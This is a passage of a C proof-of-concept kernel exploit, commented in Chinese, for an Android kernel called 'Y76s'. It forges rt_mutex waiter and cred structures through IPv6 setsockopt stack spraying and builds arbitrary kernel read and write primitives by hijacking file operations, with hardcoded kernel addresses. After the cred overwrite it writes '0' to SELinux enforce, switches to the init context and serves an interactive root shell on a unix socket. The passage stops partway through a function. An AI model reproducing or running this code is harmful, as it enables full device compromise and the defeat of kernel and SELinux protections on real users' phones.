/* y76_poc.c — Y76s 端到端 PoC
 * 流程：KernelSnitch(0x380) → base=mm&~0x7fff → skb 喷溅 payload
 *      → EDEADLK → waiter 用 pselect 写 W 的 6 个字段 → sched_setattr 触发
 * 判据：链干净返回 ⇒ 设备不崩；payload 未落地 / 映射错 ⇒ 崩
 * 布局（Y76s）：W = bits+0x30 ⇒ W+0 = global word 6, W+0x38 = word 13
 */
#define _GNU_SOURCE
#include <time.h>
static long long g_t_hit_us = 0;
static volatile long long g_cs_t5 = 0, g_cs_t6 = 0;
static volatile long long g_cmd_us = 0, g_paused_us = 0, g_open_us = 0;
static long long now_us(void){ struct timespec z; clock_gettime(CLOCK_MONOTONIC,&z); return (long long)z.tv_sec*1000000LL + z.tv_nsec/1000; }
#include <stdio.h>
#include <string.h>
#include <unistd.h>
#include <errno.h>
#include <stdint.h>
#include <stddef.h>
#include <stdlib.h>
#include <sched.h>
#include <pthread.h>
#include <sys/mman.h>
#include <sys/socket.h>
#include <sys/syscall.h>
#include <stdarg.h>
#include <sys/un.h>
#include <sys/uio.h>
#include <sys/select.h>
#include <sys/resource.h>
#include <sys/time.h>
#include <fcntl.h>
#include <signal.h>
#include <sys/wait.h>
#include <sys/stat.h>
#include <sys/mount.h>
#include <dirent.h>
#include <netinet/in.h>
#include <linux/futex.h>
#include <time.h>
#include "kernelsnitch/kernelsnitch.h"

#define NFDS        320
#define LOCK_OFF    0xef0
#define W0_OFF      0x2220
#define SKB_SEND    (32*1024*2)

static volatile uint32_t *f_target,*f_wait,*f_chain;

/* ===== perf 采样：算 waiter 线程的 stack_base，进而得到 W ===== */
#include <linux/perf_event.h>

/* ===== ipv6 greqs 载体（参考 4.14-GhostLock-Root 的 G3 stamp） =====
 * setsockopt(AF_INET6, IPPROTO_IPV6, 46=MCAST_JOIN_SOURCE_GROUP, buf, 264)
 * do_ipv6_setsockopt 把 264 字节拷到自己的栈帧 SP+0x30
 *   greqs = E - 0x270,  W = E - 0x1E0 = greqs + 0x90
 * 我们只关心"拷贝落点"，用 family=0 让它返回 -EADDRNOTAVAIL
 */
static int g_greqs_sock = -1;

static int greqs_setup(void) {
  g_greqs_sock = socket(AF_INET6, SOCK_DGRAM, 0);
  return g_greqs_sock;
}

/* 把 264 字节 payload 塞进 group_source_req 并通过 setsockopt 落到内核栈 */
static int greqs_stamp(const unsigned char *stamp264) {
  if (g_greqs_sock < 0) return -1;
  errno = 0;
  int rc = setsockopt(g_greqs_sock, IPPROTO_IPV6, 46 /* MCAST_JOIN_SOURCE_GROUP */,
                      stamp264, (socklen_t)264);
  /* 期望返回 -1 且 errno == EADDRNOTAVAIL */
  return (rc == 0) ? 0 : -errno;
}

#define HW_PAGES 64   /* perf ring 数据区页数（256KB） */
static uint64_t g_ips[512]; static int g_nips = 0;
static uint64_t g_sel = 0;
static uint64_t g_dwin = 0;    /* scratch 线程的窗口：dummy + fake_lock 备选 */
static volatile int g_stage = 0;
static uint64_t g_cwin = 0, g_bwin = 0;
static uint64_t g_sel_slide = 0;
static uint64_t g_uhid_slot = 0; static uint64_t g_uhid_fops_orig = 0;
static uint64_t pst_tgt(void) { const char *e = getenv("KS_PSTAMP_OFF"); return g_uhid_slot + (e ? strtoull(e, 0, 0) : 0x18ULL); }
static uint64_t g_tr_init = 0; static int g_tr_init_ok = 0;
static uint64_t g_uhid_lnext = 0; static int g_uhid_lnext_ok = 0;   /* v4.45: save misc_list.next of uhid node */
static int g_memfd_early = -1;
static uint64_t g_bootid_data = 0;   /* boot_id ctl_table.data 字段地址（+slide）*/
static uint64_t g_read_target = 0;
static uint64_t g_init_task = 0;
static int g_use_mm = 0;
static char **g_argv_g = 0;     /* 供 execv 重启自身 */

/* ★ 选举协议（exploit 内）：park 后轮询 geteuid()；==0 就开 @rootwin 服务 */
static void rootwin_serve(void) {
    struct sockaddr_un sa;
    int s = socket(AF_UNIX, SOCK_STREAM, 0);
    if (s < 0) return;
    memset(&sa, 0, sizeof sa);
    sa.sun_family = AF_UNIX;
    sa.sun_path[0] = 0;
    strncpy(sa.sun_path + 1, "rootwin", sizeof(sa.sun_path) - 2);
    socklen_t sl = (socklen_t)(offsetof(struct sockaddr_un, sun_path) + 1 + 7);
    if (bind(s, (struct sockaddr *)&sa, sl) < 0) { close(s); return; }
    if (listen(s, 8) < 0) { close(s); return; }
    { int fd = open("/data/local/tmp/rootd.log", O_WRONLY|O_CREAT|O_APPEND, 0644);
      if (fd >= 0) { dprintf(fd, "EXPLOIT-ROOT pid=%d uid=%d euid=%d serving @rootwin\n",
                             (int)getpid(), (int)getuid(), (int)geteuid()); close(fd); } }
    for (;;) {
        int c = accept(s, NULL, NULL);
        if (c < 0) { if (errno == EINTR) continue; break; }
        pid_t p = fork();
        if (p == 0) {
            dup2(c, 0); dup2(c, 1); dup2(c, 2);
            if (c > 2) close(c);
            setresgid(0,0,0); setresuid(0,0,0);
            execl("/system/bin/sh", "sh", "-i", (char *)NULL);
            _exit(127);
        }
        close(c);
    }
}


/* ★ 选举线程：TRIGGER 前一刻创建 ⇒ 它成为最新任务（tail）
 *   若之后有 cred 写命中它（geteuid()==0）⇒ 立刻开 @rootwin 服务 */
static void elect_probe(void) {
    static int done = 0;
    if (done) return;
    done = 1;
    const char *paths[] = {
        "/data/local/tmp/kdom_probe", "/sdcard/kdom_probe",
        "/dev/kdom_probe", "/data/kdom_probe", "/data/system/kdom_probe", NULL };
    for (int i = 0; paths[i]; i++) {
        int fd = open(paths[i], O_WRONLY|O_CREAT|O_APPEND, 0666);
        if (fd >= 0) { ssize_t w = write(fd, "KDOM\n", 5); (void)w; close(fd); }
    }
    { int fd = open("/dev/kmsg", O_WRONLY);
      if (fd >= 0) { ssize_t w = write(fd, "<6>KDOM-KMSG probe\n", 18); (void)w; close(fd); } }
    chmod("/data/local/tmp/kdom_chmod_target", 0777);
    chown("/data/local/tmp/kdom_chmod_target", 0, 0);
    /* 已存在的文件（shell 预创建）上试 chmod → 可从 shell 看 mode 变化 */
    chmod("/data/local/tmp/probe_target", 0777);
    /* 尝试换域：写 /proc/self/attr/current（setcon 等效） */
    { int fd = open("/proc/self/attr/current", O_WRONLY);
      if (fd >= 0) { ssize_t w = write(fd, "u:r:init:s0", 11); (void)w; close(fd); } }
    { int fd = open("/proc/self/attr/exec", O_WRONLY);
      if (fd >= 0) { ssize_t w = write(fd, "u:r:init:s0", 11); (void)w; close(fd); } }
    /* 尝试 kill 一个测试进程（观察是否消失） */
    /* 从 /data/local/tmp/kill_pid 读 pid 并 kill */
    { int fd = open("/data/local/tmp/kill_pid", O_RDONLY);
      if (fd >= 0) { char b[32] = {0}; ssize_t r = read(fd, b, 31); (void)r; close(fd);
        int kp = atoi(b); if (kp > 1) kill(kp, SIGKILL); } }
}
static void elect_action(void) {
    syscall(SYS_prctl, 15 /*PR_SET_NAME*/, "ELECTGT", 0, 0, 0);
    /* ★ 先写 enforce（policy: allow kernel selinuxfs file write）再跑其他探针 */
    int ef0 = open("/sys/fs/selinux/enforce", O_WRONLY);
    if (ef0 >= 0) { ssize_t wr0 = write(ef0, "0", 1); (void)wr0; close(ef0); }
    elect_probe();
    int ef = open("/sys/fs/selinux/enforce", O_WRONLY);
    if (ef >= 0) { ssize_t wr = write(ef, "0", 1); int we = errno; close(ef);
      { int fd = open("/data/local/tmp/rootd.log", O_WRONLY|O_CREAT|O_APPEND, 0644);
        if (fd >= 0) { dprintf(fd, "PERMISSIVE-TRY(elect) pid=%d ret=%zd errno=%d\n", (int)getpid(), wr, we); close(fd); } } }
    else { int oe = errno;
      { int fd = open("/data/local/tmp/rootd.log", O_WRONLY|O_CREAT|O_APPEND, 0644);
        if (fd >= 0) { dprintf(fd, "PERMISSIVE-OPEN-FAIL(elect) pid=%d errno=%d\n", (int)getpid(), oe); close(fd); } } }
    rootwin_serve();
}
/* ★ 检测补齐：线程自报两个视图
   - cred 视图：getuid()/geteuid()   （syscall 用 cred 0x638）
   - real_cred 视图：/proc/self/status 的 Uid / CapEff （内核 get_task_cred → real_cred 0x800）*/
static void report_self(const char *tag) {
    if (!getenv("KS_RPT")) return;   /* ★ 回退实验：默认不执行（怀疑它影响了 wptr 链） */
    int tid = (int)syscall(SYS_gettid);
    int ru = (int)getuid(), eu = (int)geteuid();
    char suid[64] = "?", scap[64] = "?";
    FILE *f = fopen("/proc/self/status", "r");
    if (f) {
      char ln[256];
      while (fgets(ln, sizeof ln, f)) {
        if (!strncmp(ln, "Uid:", 4)) { char *p = ln + 4; while (*p==' '||*p=='\t') p++;
          char *q = strchr(p, '\n'); if (q) *q = 0; snprintf(suid, sizeof suid, "%s", p); }
        else if (!strncmp(ln, "CapEff:", 7)) { char *p = ln + 7; while (*p==' '||*p=='\t') p++;
          char *q = strchr(p, '\n'); if (q) *q = 0; snprintf(scap, sizeof scap, "%s", p); }
      }
      fclose(f);
    }
    int fd = open("/data/local/tmp/rpt.log", O_WRONLY|O_CREAT|O_APPEND, 0644);
    if (fd >= 0) {
      dprintf(fd, "RPT tag=%s tid=%d euid=%d uid=%d status_uid=%s capeff=%s\n",
              tag ? tag : "-", tid, eu, ru, suid, scap);
      close(fd);
    }
}

/* ★ cred-stamp: 假 cred 镜像（放在 greqs 264B 栈窗 W）与线程
   —— 参照 Y7s --cred-stamp：usage/uid..caps/security→W+0xB0/user_ns/fake tsec(sid=1) */
#ifndef MCAST_JOIN_SOURCE_GROUP
#define MCAST_JOIN_SOURCE_GROUP 46
#endif
#define Y76_INIT_USER_NS 0xffffff8009f7b1c0ULL

static void build_cred_image(unsigned char *img, uint64_t W) {
  memset(img, 0, 0xC0);   /* v2.16: 只清 0..0xC0，保留 img+0xC0..0x108（= geometry 区，w0..w9 落处），避免 setsockopt 把几何清零 */
  *(uint32_t *)(img + 0x00) = 0x40000000u;          /* usage：永不释放 */
  /* uid/gid/euid/egid/fsuid/fsgid (0x04..0x24) 全部 0 */
  *(uint64_t *)(img + 0x30) = 0x3fffffffffULL;      /* cap_permitted */
  *(uint64_t *)(img + 0x38) = 0x3fffffffffULL;      /* cap_effective */
  *(uint64_t *)(img + 0x40) = 0x3fffffffffULL;      /* cap_bset */
  { const char *ts = getenv("KS_TSEC");              /* ★ 兜底：security -> PID1 活 tsec */
    *(uint64_t *)(img + 0x78) = ts ? strtoull(ts, 0, 0) : (W + 0xB0); }
  *(uint64_t *)(img + 0x88) = Y76_INIT_USER_NS + g_sel_slide;  /* user_ns */
  { const char *us = getenv("KS_USER");      /* ★ 兜底：user / group_info */
    if (us) *(uint64_t *)(img + 0x80) = strtoull(us, 0, 0); }
  { const char *gi = getenv("KS_GRPINFO");
    if (gi) *(uint64_t *)(img + 0x90) = strtoull(gi, 0, 0); }
  *(uint32_t *)(img + 0xB0) = 0;                    /* tsec osid */
  *(uint32_t *)(img + 0xB4) = 1;                    /* tsec sid = SECINITSID_KERNEL */
}


/* ★ KS_MISC1: 桥（scheme-1）布局：F=miscdevice=B(configfs_buffer) at C+0, T(fops)=C+0x20 */
static uint64_t g_br_target = 0, g_br_size = 0;   /* C = g_cs_win */
static uint64_t g_br_next = 0;                     /* F.list.next（原 head.next；KS_MISC_NEXT） */
static int g_fasthead_ok = 0;
/* v5.76 O3: relocate fake fops T to a stable kernel data buffer (modprobe_path) */
#define Y76_MODPROBE_PATH 0xffffff800a4dc028ULL
static uint64_t g_stable_T = 0;
static uint64_t g_bootid_orig = 0;
static int g_bootid_orig_saved = 0;
static int g_bootid_direct_ok = -1;
static unsigned long g_bootid_fast_hits = 0;
static unsigned long g_bootid_slow_hits = 0;
static unsigned char g_modprobe_orig[0x90];
static int g_modprobe_saved = 0;
static int fop_move_to(uint64_t newfop);
static int o3_stabilize_t(void);
static volatile int g_br_hammer = 1, g_br_stopped = 0, g_br_rf = 0, g_br_paused = 0;
static int g_br_fd = -1;
static int g_child_fd = -1;
static volatile int g_sid_flag = 0;
static void *sid_helper_fn(void *a) { (void)a;
  while (!g_sid_flag) usleep(200);
  int i = 0, le = 0;
  for (i = 0; i < 30000; i++) {
    int f = open("/data/.gl_rootproof", O_WRONLY|O_CREAT|O_TRUNC, 0600);
    if (f >= 0) { ssize_t w = write(f, "GLROOT-HELPER\n", 14); char _hb[160]; int _hn = snprintf(_hb, sizeof _hb, "FINM SIDHELPER open=%d write=%zd errno=%d i=%d\n", f, (int)w, errno, i); write(1, _hb, (size_t)(_hn > 0 ? _hn : 0)); close(f); break; }
    le = errno;
    usleep(2000);
  }
  { char _hb[160]; int _hn = snprintf(_hb, sizeof _hb, "FINM SIDHELPER done tries=%d last_errno=%d\n", i, le); write(1, _hb, (size_t)(_hn > 0 ? _hn : 0)); }
  return NULL; }
   /* v5.28: pre-opened /data/local/tmp/child_alive (shell domain) */
static unsigned char g_vop_data[16];
static volatile int g_vop_len = 0, g_vop_flag = 0, g_vop_done = 0, g_vop_ret = 0;   /* v3.15 victim-side op */
static volatile int g_vop_disabled = 0;   /* v3.23: earlyheal 期间临时禁用 victimop */
static unsigned char *g_ko = 0; static size_t g_ko_size = 0; static int g_ko_fd = -1;
static int g_perm_ok = 0;
static int br_stamp(int rf, uint64_t target, uint64_t size);
static int br_kread(uint64_t addr, void *out, size_t n);
static int br_kwrite(uint64_t addr, const void *in, size_t n);
static volatile int g_br_rc = -999;
static uint64_t g_W;   /* forward decl (defined later) */
static int g_snapfd = -1;                 /* v4.70/4.73 ctx.log 通道（高位 fd） */
static volatile unsigned g_snap_tick = 0;
static volatile int waiter_tid;            /* 定义在下面，先声明供快照引用 */
static volatile unsigned g_stamp_seq = 0, g_cur_stamp_seq = 0;  /* v4.75: 主/waiter 对齐 seq */
static void wtrace(const char *fmt, ...);  /* v4.73 写入时间线 */
static void snap_emit(const char *s, size_t n);
static void rle(const char *fmt, ...);
static volatile char g_phase[48] = "init";      /* v4.74 阶段标记（信号处理器读） */
static void snap_threads(const char *tag);
static uint64_t find_self_task_early(void);
static void install_sigs(void);
static uint64_t gw_c(void);
static int br_usable(void){ return g_br_fd >= 0 && g_br_fd != 500; }  /* v4.76: pre-open 的 early 桥 fd=500 不可 pread(ESPIPE) */
#define Y76_NULL_FOPS 0xffffff8009b88960ULL   /* v4.78: /dev/null null_fops (relocs: +8 null_lseek,+10 read_null,+18 write_null,+20/+28 iter,+b0 splice) */
static int fop_null_surgery(const char *tag);
static volatile int g_stamp_done = 0;   /* ★ Y7s: stamp 状态握手（1=成功 2=失败） */
static volatile int g_pselect_entered = 0, g_pselect_calls = 0, g_pselect_ret = -999, g_pselect_errno = 0, g_stamp_calls = 0;
static volatile int g_br_done = 0;   /* v2.21: main 的 trigger 完成标志（waiter 纯自旋等待） */
static volatile int g_stage2 = 0;   /* v3.0: pre-open restage (zero T.open/T.release etc.) */
static void build_bridge_image(unsigned char *img, uint64_t C, uint64_t target, uint64_t size) {
  memset(img, 0, 264);
  if (getenv("KS_V3") && g_br_rf) {   /* v3.1: read 模式（Y7s 文本读路径 configfs_read_file：B.count/B.page） */
    *(uint64_t *)(img + 0x10) = size;           /* B.count (== F.minor qword) */
    *(uint64_t *)(img + 0x20) = target;         /* B.page == F.fops */
    *(uint64_t *)(img + 0x28) = g_br_next ? g_br_next : (g_uhid_slot + 0x18);
    *(uint64_t *)(img + 0x40) = 0xffffff8009583e00ULL + g_sel_slide;  /* T.read = configfs_read_file.cfi_jt */
    *(uint64_t *)(img + 0x48) = 0xffffff8009580cc8ULL + g_sel_slide;  /* T.write = configfs_write_bin_file.cfi_jt */
    *(uint32_t *)(img + 0x60) = 0;              /* B.need_read_fill */
    return;
  }
  if (getenv("KS_V3") && !g_br_rf) {   /* v3.0: 绝对地址对齐 Y7s 布局（窗口基 C=0x3C70, waiter=C+0x70） */
    uint64_t wt = C + 0x70, R = C + 0x28, fk = C + 0xC0;
    *(uint64_t *)(img + 0x10) = 0xFFFFFFFF00000000ULL | (uint64_t)(getenv("KS_ION") ? 127 : 239); /* F.minor | B.count */
    *(uint64_t *)(img + 0x18) = 0xffffff8009933649ULL + g_sel_slide;  /* F.name */
    *(uint64_t *)(img + 0x20) = C + 0x30;      /* F.fops = T */
    *(uint64_t *)(img + 0x30) = 0;             /* T.owner */
    *(uint64_t *)(img + 0x38) = 0;             /* T.llseek */
    *(uint64_t *)(img + 0x40) = 0xffffff8009583be0ULL + g_sel_slide; /* T.read  = configfs_read_bin_file */
    *(uint64_t *)(img + 0x48) = (getenv("KS_TEXTWRITE") ? 0xffffff8009580b00ULL : 0xffffff8009580cc8ULL) + g_sel_slide; /* T.write: 文本写 or bin 写 */
    *(uint32_t *)(img + 0x60) = 0;             /* B.need_read_fill */
    img[0x64] = 0; img[0x65] = 0;
    *(uint64_t *)(img + 0x68) = target;        /* B.bin_buffer */
    *(uint32_t *)(img + 0x70) = (uint32_t)size;/* B.bin_buffer_size (waiter tree parent_color) */
    *(uint64_t *)(img + 0x70) = g_sel - 8;     /* waiter tree parent_color = A-8 */
    *(uint64_t *)(img + 0x78) = R;             /* waiter rb_right = R */
    *(uint64_t *)(img + 0x80) = 0;             /* waiter rb_left */
    *(uint64_t *)(img + 0x88) = wt + 0x18; *(uint64_t *)(img + 0x90) = getenv("KS_T_OPEN_SIMPLE") ? (0xffffff80095860b4ULL + g_sel_slide) : (wt + 0x18); *(uint64_t *)(img + 0x98) = getenv("KS_FLUSH0") ? 0 : (wt + 0x18);   /* v3.33: flush 槽可置 0（test）；v4.83: open 槽可指 simple_open.cfi_jt */
    *(uint64_t *)(img + 0xA0) = 0;             /* waiter task */
    *(uint64_t *)(img + 0xA8) = fk;            /* waiter lock = fake_lock at C+0xC0 */
    *(uint32_t *)(img + 0xB0) = 130;           /* waiter prio */
    *(uint64_t *)(img + 0xC0) = 0;             /* fake rt_mutex.wait_lock */
    *(uint64_t *)(img + 0xC8) = 0;             /* .waiters.rb_root */
    *(uint64_t *)(img + 0xD0) = wt;            /* .waiters.rb_leftmost */
    *(uint64_t *)(img + 0xD8) = 0;             /* .owner */
    if (!getenv("KS_NOGEOM")) { *(uint64_t *)(img + 0xF0) = g_sel - 8; *(uint64_t *)(img + 0xF8) = R; *(uint64_t *)(img + 0x100) = 0; } /* geometry (v3.11: KS_NOGEOM 可关) */
    if (g_stage2) {   /* v3.10 stage-2: zero only T.open/T.release slots (0x90..0xB8); keep fake_lock (rb_leftmost!) */
      for (int i = 0x90; i < 0xC0; i += 8) *(uint64_t *)(img + i) = 0;
    }
    return;
  }
  /* ★ v2.15: 对齐 Y7s greqs 布局 —— fake_lock@img+0、F@img+0x30、T@img+0x50、B@img+0x80（读模式 B@0x30） */
  if (g_br_rf) {   /* ★ read_file 模式：B+0x00=count, B+0x10=page(target), T.read=configfs_read_file.cfi_jt */
    *(uint64_t *)(img + 0x30) = size;
    *(uint64_t *)(img + 0x40) = target;
    *(uint64_t *)(img + 0x48) = g_br_next ? g_br_next : (g_uhid_slot + 0x18);
    *(uint64_t *)(img + 0x60) = 0xffffff8009583e00ULL + g_sel_slide;  /* configfs_read_file.cfi_jt */
    *(uint64_t *)(img + 0x68) = 0xffffff8009580cc8ULL + g_sel_slide;  /* configfs_write_bin_file.cfi_jt */
    *(uint32_t *)(img + 0x80) = 0;
    return;
  }
  *(uint32_t *)(img + 0x30) = getenv("KS_ION") ? 127 : 239;   /* v2.29: KS_ION → F.minor = /dev/ion 127 */
  *(uint64_t *)(img + 0x38) = 0xffffff8009933649ULL + g_sel_slide; /* F.name (valid str) */
  *(uint64_t *)(img + 0x40) = C + 0x50;                  /* F.fops = T (v2.15: T@img+0x50) */
  *(uint64_t *)(img + 0x48) = g_br_next ? g_br_next : (g_uhid_slot + 0x18);
  /* T at img+0x50 */
  *(uint64_t *)(img + 0x50) = 0;                         /* T.owner */
  *(uint64_t *)(img + 0x58) = getenv("KS_LLSEEK_NZ") ? 1ULL : 0ULL;   /* T.llseek */
  if (!getenv("KS_BR_NOP")) {
  *(uint64_t *)(img + 0x60) = 0xffffff8009583be0ULL + g_sel_slide; /* T.read  = configfs_read_bin_file.cfi_jt */
  *(uint64_t *)(img + 0x68) = 0xffffff8009580cc8ULL + g_sel_slide; /* T.write = configfs_write_bin_file.cfi_jt */
  }
  /* B fields (B == F) */
  *(uint32_t *)(img + 0x80) = 0;                         /* need_read_fill */
  img[0x84] = 0; img[0x85] = 0;
  *(uint64_t *)(img + 0x88) = target;                    /* bin_buffer */
  *(uint32_t *)(img + 0x90) = (uint32_t)size;            /* bin_buffer_size */
  *(uint32_t *)(img + 0x94) = 0;
  if (getenv("KS_BR_GATE")) img[0x85] = 1;
  /* ★ v2.18: geometry 三字 = rb_node（拷贝尾 24B）——parent_color / rb_right / rb_left
     依据用户判读：264=0xF0+0x18，三字落在拷贝内；值按 pair 写 case-1：A-8 / R(自引用=C+0x48) / 0 */
  if (!getenv("KS_NOGEOM")) {   /* v2.22 对照实验：KS_NOGEOM 时 geometry 保持 0（看是否回到 rb_erase_cached） */
  *(uint64_t *)(img + 0xF0) = g_sel - 8;   /* parent_color = A-8（A=misc_list 头，已 slide） */
  *(uint64_t *)(img + 0xF8) = C + 0x48;    /* rb_right = R = F+0x18（F=C+0x30，自引用） */
  *(uint64_t *)(img + 0x100) = 0;          /* rb_left = 0 */
  }
  /* v2.41/v2.51: waiter segment; offset via KS_WOFF (default 0x90; IPv4 stamp landing 0x3C70 -> 0x70) */
  if (!getenv("KS_NOWAITER")) {
    uint64_t woff = getenv("KS_WOFF") ? strtoull(getenv("KS_WOFF"), 0, 0) : 0x90ULL;
    uint64_t wt = C + woff;
    /* fake rt_mutex at img+0 (wait_lock/rb_root/rb_leftmost/owner) */
    *(uint64_t *)(img + 0x00) = 0;              /* wait_lock */
    *(uint64_t *)(img + 0x08) = 0;              /* rb_root */
    *(uint64_t *)(img + 0x10) = wt;             /* rb_leftmost = waiter */
    *(uint64_t *)(img + 0x18) = 0;              /* owner */
    if (getenv("KS_EMPTYNODE")) {
      /* v2.52: make RB_EMPTY_NODE(waiter) true -> rt_mutex_dequeue skips rb_erase_cached */
      *(uint64_t *)(img + woff + 0x00) = wt;         /* parent_color = node itself */
      *(uint64_t *)(img + woff + 0x08) = 0;          /* rb_right */
      *(uint64_t *)(img + woff + 0x10) = 0;          /* rb_left */
    } else {
    *(uint64_t *)(img + woff + 0x00) = g_sel - 8;   /* tree.parent_color = A-8 */
    *(uint64_t *)(img + woff + 0x08) = C + 0x48;    /* rb_right = R */
    *(uint64_t *)(img + woff + 0x10) = 0;           /* rb_left = 0 */
    }
    *(uint64_t *)(img + woff + 0x18) = wt + 0x18;   /* pi_tree parent */
    *(uint64_t *)(img + woff + 0x20) = wt + 0x18;   /* pi_tree right */
    *(uint64_t *)(img + woff + 0x28) = wt + 0x18;   /* pi_tree left */
    *(uint64_t *)(img + woff + 0x30) = 0;           /* task */
    *(uint64_t *)(img + woff + 0x38) = C;           /* lock = fake_lock (= C) */
    *(uint32_t *)(img + woff + 0x40) = 130;         /* prio */
  }
  if ((unsigned)(0xF0 + 0x18) > 264) { printf("BAD delta layout\n"); }   /* v2.18 断言：delta+0x18<=264 */
}

static volatile int g_cs_tid = 0, g_cs_cmd = 0, g_cs_ready = 0;
static uint64_t g_self_task = 0;
static uint64_t g_ms_next = 0, g_ms_prev = 0; static int g_ms_have = 0;
static uint64_t g_cs_win = 0;
static uint64_t g_cs_base_probe = 0;
static volatile int g_cs_stamp_rc = -999, g_cs_stamp_errno = -999;
static uint64_t g_fake_cred = 0;

static void *cred_stamp_thread(void *arg) {
  int tid = (int)syscall(SYS_gettid);
  int s; unsigned char buf[264];
  int i = 0, r = 0;
  (void)arg;
  g_cs_tid = tid; g_cs_ready = 1;
  while (g_cs_cmd != 1) usleep(1000);
  s = socket(AF_INET6, SOCK_DGRAM, 0);
  memset(buf, 0, sizeof buf);
  /* ★ 单调用点：hammer 与最终 stamp 走同一行 setsockopt（Y7s 注释：拷贝目标依赖调用帧） */
  for (;;) {
    int final = 0, brmode = 0;
    if (getenv("KS_WSTAMP") && g_cs_cmd == 5) { usleep(1000); continue; }   /* v2.9: 只跳过 cmd5（bridge stamp→waiter）；CS 仍处理 cmd1/2/3 握手（v2.8 误跳过 1/2 → main 等 4s → waiter 超时） */
    if (g_cs_cmd == 3) { final = 1;
      if (getenv("KS_MISC1")) build_bridge_image(buf, g_cs_win, g_br_target, g_br_size);
      else build_cred_image(buf, g_cs_win);
      if (getenv("KS_CSFAM")) {   /* ★ 测试：把 group/source 的 ss_family 设成 AF_INET6(10) */
        *(uint16_t *)(buf + 8) = 10; *(uint16_t *)(buf + 136) = 10; } }
    else if (g_cs_cmd == 5) { brmode = 1; g_cs_t5 = now_us(); build_bridge_image(buf, g_cs_win, g_br_target, g_br_size); }
    else if (getenv("KS_MISC1") && !g_br_hammer) {
      /* 暂停：纯用户态自旋（不动内核栈窗），可被 cmd5 或 g_br_hammer 唤醒 */
      g_br_paused = 1;
      while (!g_br_hammer && g_cs_cmd != 5) __asm__ __volatile__("yield" ::: "memory");
      g_br_paused = 0;
      continue;
    }
    errno = 0;
    r = setsockopt(s, IPPROTO_IPV6, MCAST_JOIN_SOURCE_GROUP, buf, 264);
    if (final) {
      g_cs_stamp_rc = r; g_cs_stamp_errno = errno;
      g_cs_cmd = 4;
      if (!getenv("KS_MISC1")) break;
      i = 0; continue;   /* ★ 同一调用点（同一 SP）继续 hammer，保持窗内容 */
    }
    if (brmode) { g_br_rc = r; g_cs_stamp_rc = r; g_cs_stamp_errno = errno; g_cs_t6 = now_us(); g_cs_cmd = 6; i = 0; continue; }
    i++;
    if (i >= 2000) {
      if (getenv("KS_MISC1") && (g_cs_cmd == 4 || g_cs_cmd == 6)) { i = 0; continue; }
      if (g_cs_cmd != 5) { g_cs_cmd = 2; while (g_cs_cmd != 3 && g_cs_cmd != 5) usleep(1000); } i = 0;
    }
  }
  g_br_stopped = 1;
  { const char *pm = getenv("KS_CSPAUSE");
    if (pm) { struct timespec zz; zz.tv_sec = 1000000; zz.tv_nsec = 0;
      syscall(SYS_nanosleep, &zz, NULL); }
    else for (;;) __asm__ __volatile__("yield" ::: "memory"); }
  return NULL;
}

static int br_stamp(int rf, uint64_t target, uint64_t size) {
  long long _t0 = now_us();
  unsigned _sq = 0;
  g_br_rf = rf; g_br_target = target; g_br_size = size;
  g_br_paused = 0; g_br_hammer = 1;
  { _sq = __sync_add_and_fetch(&g_stamp_seq, 1); g_cur_stamp_seq = _sq; g_cur_stamp_seq = _sq; }
  if (rf == 0) { int _h = 0; if (g_W > 0x1000) { uint64_t _T = gw_c() + 0x30; if (target < _T + 0xb8 && target + size > _T) _h = 1; } wtrace("path=stamp seq=%u g2=%d target=%#llx size=%llu hitsT=%d", _sq, (int)g_stage2, (unsigned long long)target, (unsigned long long)size, _h); }
  g_cs_cmd = 5;
  { int _try = 0; long long _lim = (getenv("KS_LONGSTAMP") && g_pselect_entered) ? 30000000LL : 6000000LL; long long _t = now_us(); while (g_cs_cmd != 6) { if (now_us() - _t >= _lim) { if (getenv("KS_RETRYSTAMP") && g_pselect_entered && _try < 4) { _try++; _t = now_us(); wtrace("path=stamp-retry n=%d", _try); continue; } break; } if (getenv("KS_FASTYIELD")) __asm__ __volatile__("yield"); else sched_yield(); } }   /* v2.60 */
  long long _t1 = now_us();
  if (g_cs_cmd != 6) { printf("BR-ERR stamp timeout cmd=%d (pselect_entered=%d calls=%d ret=%d errno=%d stamp_calls=%d)\n", g_cs_cmd, g_pselect_entered, g_pselect_calls, g_pselect_ret, g_pselect_errno, g_stamp_calls); fflush(stdout); g_stamp_done = 2; return -1; }
  if (rf == 0) wtrace("path=stamp-done target=%#llx size=%llu rc=0", (unsigned long long)target, (unsigned long long)size);  /* 注意: 上面 return 前的失败路径未单独记 */
  g_br_hammer = 0;
  if (getenv("KS_TIME") && g_cs_t5 && g_cs_t6 >= g_cs_t5) printf("CS rebuild=%lld us (t5→t6)\n", (g_cs_t6 - g_cs_t5)); if (getenv("KS_TIME")) fflush(stdout);
  if (getenv("KS_NOPAUSED")) { g_br_paused = 1; } else { long long _t = now_us(); while (!g_br_paused && now_us() - _t < 6000000) { if (getenv("KS_FASTYIELD")) __asm__ __volatile__("yield"); else sched_yield(); } }   /* v3.13: KS_NOPAUSED 时直接置 paused */
  long long _t2 = now_us();
  if (!g_br_paused) { printf("BR-ERR pause timeout\n"); fflush(stdout); g_stamp_done = 2; return -1; }
  g_cmd_us = _t1-_t0; g_paused_us = _t2-_t1;   /* v1.23: 存内存，不在关键路径打印 */
  g_stamp_done = 1;
  return 0;
}
static int br_kread(uint64_t addr, void *out, size_t n) {
  if (br_stamp(1, addr, n) != 0) { printf("kread: stamp fail addr=%#llx n=%zu\n", (unsigned long long)addr, n); fflush(stdout); return -1; }
  memset(out, 0, n);
  { ssize_t r = pread(g_br_fd, out, n, 0); if (r < 0) { printf("kread: pread fail r=%zd errno=%d fd=%d\n", r, errno, g_br_fd); fflush(stdout); } return (int)r; }
}
static int br_kwrite(uint64_t addr, const void *in, size_t n) {
  { unsigned long long _hv = 0; if (in && n >= 8) { uint64_t _t; memcpy(&_t, in, 8); _hv = (unsigned long long)_t; } else if (in && n) { uint64_t _t = 0; memcpy(&_t, in, n); _hv = (unsigned long long)_t; }
    { int _h = 0; if (g_W > 0x1000) { uint64_t _T = gw_c() + 0x30; if (addr < _T + 0xb8 && addr + n > _T) _h = 1; } wtrace("path=kwrite addr=%#llx len=%zu v=%#llx hitsT=%d", (unsigned long long)addr, n, _hv, _h); } }
  int vop = (getenv("KS_VICTIMOP") && n <= 16 && !g_vop_disabled);   /* v3.23 */
  if (vop) { memcpy(g_vop_data, in, n); g_vop_len = (int)n; g_vop_done = 0; g_vop_flag = 1; }   /* v3.16: flag before stamp */
